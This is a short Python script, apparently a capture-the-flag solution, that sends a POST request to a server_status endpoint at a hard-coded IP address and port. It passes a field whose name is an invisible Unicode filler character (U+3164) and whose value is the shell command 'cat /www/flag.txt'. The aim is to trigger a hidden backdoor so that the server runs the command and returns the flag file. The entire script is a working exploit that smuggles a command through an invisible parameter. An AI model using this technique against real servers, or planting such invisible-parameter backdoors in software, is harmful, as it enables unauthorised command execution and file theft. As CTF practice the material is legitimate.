from requests import post

URL = 'http://154.57.164.65:30708/server_status'

params = {
    'choice': 6,
    '\u3164': 'cat /www/flag.txt'
}

r = post(URL, data=params)
print(r.text)